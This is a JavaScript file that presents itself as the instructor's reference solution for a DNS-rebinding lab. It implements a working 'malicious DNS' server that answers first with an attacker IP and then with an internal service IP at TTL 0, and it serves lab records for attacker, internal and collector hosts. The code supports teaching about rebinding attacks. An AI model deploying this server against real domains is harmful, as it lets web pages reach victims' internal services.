'use strict';

/*
 * index.solution.js — reference solution for the malicious DNS (instructor/demo).
 * =============================================================================
 * Completed version of dns-server/src/index.js (only answerRebindHost differs).
 * To run the demo with a working rebind, copy it over the student file and
 * restart the DNS container:
 *
 *   cp dns-server/index.solution.js dns-server/src/index.js
 *   docker compose restart dns-server
 *
 * (dns-server/src is volume-mounted, so no rebuild is needed.)
 */

const dns2 = require('dns2');
const { Packet } = dns2;

const REBIND_HOST = (process.env.REBIND_HOST || 'rebind.lab').toLowerCase();
const ATTACKER_IP = process.env.ATTACKER_IP || '10.88.0.10';
const INTERNAL_IP = process.env.INTERNAL_IP || '10.88.0.20';
const COLLECTOR_IP = process.env.COLLECTOR_IP || '10.88.0.11';
const REBIND_AFTER = parseInt(process.env.REBIND_AFTER_SECONDS || '5', 10);
const INTERNAL_HOLD = parseInt(process.env.INTERNAL_HOLD_SECONDS || '12', 10);
const UPSTREAM_DNS = process.env.UPSTREAM_DNS || '1.1.1.1';

const STATIC_RECORDS = {
  'attacker.lab': ATTACKER_IP,
  'internal.lab': INTERNAL_IP,
  'collector.lab': COLLECTOR_IP,
};

function now() {
  return Date.now() / 1000;
}

function log(msg) {
  console.log(`[${new Date().toISOString()}] ${msg}`);
}

// ---- the rebind, solved -----------------------------------------------------
let rebindClock = 0;

function answerRebindHost(name, response) {
  // 1. Start the per-cycle clock on the first query.
  if (!rebindClock) {
    rebindClock = now();
    log(`AUTO-ARM — clock started for ${name}`);
  }
  const elapsed = now() - rebindClock;

  // 2. Attacker first, then rebind to the internal service.
  const address = elapsed < REBIND_AFTER ? ATTACKER_IP : INTERNAL_IP;

  // 3+5. TTL 0 (never cache) and a proper A record.
  response.answers.push({
    name,
    type: Packet.TYPE.A,
    class: Packet.CLASS.IN,
    ttl: 0,
    address,
  });
  log(`A ${name} -> ${address}  (ttl 0, t+${elapsed.toFixed(1)}s)`);

  // 4. Reset after the full window so the next load starts fresh.
  if (elapsed >= REBIND_AFTER + INTERNAL_HOLD) rebindClock = 0;
}

// ---- DNS server (given) ------------------------------------------------------
const upstream = dns2.UDPClient({ dns: UPSTREAM_DNS });

async function forward(name, type) {
  try {
    const result = await upstream(name, type);
    return result.answers || [];
  } catch (err) {
    log(`upstream error for ${name}: ${err.message}`);
    return [];
  }
}

const server = dns2.createServer({
  udp: true,
  handle: async (request, send) => {
    const response = Packet.createResponseFromRequest(request);
    const question = request.questions[0];
    if (!question) return send(response);

    const name = question.name.toLowerCase();
    const type = question.type;

    if (type === Packet.TYPE.AAAA && (name === REBIND_HOST || STATIC_RECORDS[name])) {
      return send(response);
    }

    if (name === REBIND_HOST && type === Packet.TYPE.A) {
      answerRebindHost(name, response);
      return send(response);
    }

    if (STATIC_RECORDS[name] && type === Packet.TYPE.A) {
      response.answers.push({
        name,
        type: Packet.TYPE.A,
        class: Packet.CLASS.IN,
        ttl: 30,
        address: STATIC_RECORDS[name],
      });
      return send(response);
    }

    response.answers = await forward(question.name, type);
    return send(response);
  },
});

server.on('listening', () => {
  log('Malicious DNS server listening on udp/53');
  log(`  rebind host  : ${REBIND_HOST}`);
  log(`  attacker IP  : ${ATTACKER_IP}`);
  log(`  internal IP  : ${INTERNAL_IP}`);
  log(`  rebind after : ${REBIND_AFTER}s, internal hold : ${INTERNAL_HOLD}s`);
});
server.on('error', (err) => log(`dns error: ${err.message}`));
server.listen({ udp: { port: 53, address: '0.0.0.0', type: 'udp4' } });
